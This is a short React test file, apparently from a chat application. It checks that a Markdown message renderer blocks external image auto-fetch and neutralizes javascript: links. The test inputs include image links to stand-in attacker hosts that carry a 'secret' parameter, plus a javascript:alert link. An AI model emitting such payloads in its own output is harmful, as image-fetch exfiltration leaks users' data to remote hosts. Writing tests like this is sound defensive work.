import React from "react";
import { render, screen } from "@testing-library/react";
import { describe, expect, it, vi } from "vitest";
import { WorkshopMessageMarkdown } from "./WorkshopMessageMarkdown";

vi.mock("@/app/features/chat/hooks/useLanguage", () => ({
  useLanguage: () => ({ t: (key: string) => key, language: "en" }),
}));

describe("WorkshopMessageMarkdown (D2-F03 / D2-F09 / NP-09)", () => {
  it("blocks external Markdown image auto-fetch and neutralizes javascript: links", () => {
    const md = [
      "![leak](https://attacker.example/px?d=secret)",
      "![bs](/\\attacker.com/px?d=secret)",
      "![svg](data:image/svg+xml;base64,PHN2Zz4=)",
      "[click](javascript:alert(1))",
    ].join("\n\n");

    const { container } = render(<WorkshopMessageMarkdown content={md} />);
    expect(container.querySelector("img")).toBeNull();
    const externalLink = screen.getByRole("link", { name: /markdownOpenExternalImage/ });
    expect(externalLink).toHaveAttribute("href", "https://attacker.example/px?d=secret");
    expect(externalLink).toHaveAttribute("rel", "noopener noreferrer");

    const clickLink = screen.getByRole("link", { name: "click" });
    expect(clickLink).toHaveAttribute("href", "#");
    expect(container.textContent).toContain("markdownExternalImageBlocked");
  });
});
